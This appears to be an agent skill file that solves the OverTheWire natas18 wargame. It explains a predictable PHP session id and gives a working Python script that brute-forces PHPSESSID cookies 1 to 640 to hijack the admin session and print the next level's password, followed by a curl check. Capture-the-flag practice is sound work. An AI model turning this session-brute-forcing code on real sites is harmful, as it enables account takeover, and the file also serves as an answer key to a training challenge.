---
name: natas-18
description: >-
  Use when solving OverTheWire natas18: given natas18 credentials, exploit the
  predictable session id (PHPSESSID = rand(1,640)) by brute-forcing the cookie
  1..640 until the admin session dumps natas19's password, and print it.
---
# natas18

Solve OverTheWire **natas18** and print **natas19's** password.

## Weakness

The session id is generated with `createID()` = `rand(1, $maxid)` where
`$maxid = 640`, and `my_session_start()` accepts **any numeric** `PHPSESSID`
cookie (`isValidID()` only checks `is_numeric`). If the cookie matches the
admin's **currently active** session, `print_credentials()` dumps natas19's
credentials. The session id space is tiny and guessable, so brute-force it.

## Approach

For each `PHPSESSID` from 1 to 640, request the page with that cookie (and the
natas18 Basic-Auth creds). When the response contains `You are an admin`, pull
natas19's password out of the `Password: <pw>` line.

## Run

Inputs: natas18 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there. It
finishes in a few seconds.

```bash
python3 solve.py <natas18_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, base64
from concurrent.futures import ThreadPoolExecutor

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas18_password>")
URL  = 'http://natas18.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas18:{PW}'.encode()).decode()
MAXID = 640

def fetch(sid):
    for _ in range(4):                      # retry transient drops (IPS on path)
        req = urllib.request.Request(URL)
        req.add_header('Authorization', 'Basic ' + AUTH)
        req.add_header('Cookie', f'PHPSESSID={sid}')
        try:
            return urllib.request.urlopen(req, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

def check(sid):
    body = fetch(sid)
    if 'You are an admin' in body:
        m = re.search(r'Password:\s*([^\s<]+)', body)
        return m.group(1) if m else None
    return None

with ThreadPoolExecutor(max_workers=10) as pool:
    for pw in pool.map(check, range(1, MAXID + 1)):
        if pw:
            print(pw)
            break
```

## Verify

Confirm the recovered password authenticates to natas19 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas19:<printed_password>" \
  http://natas19.natas.labs.overthewire.org/
```
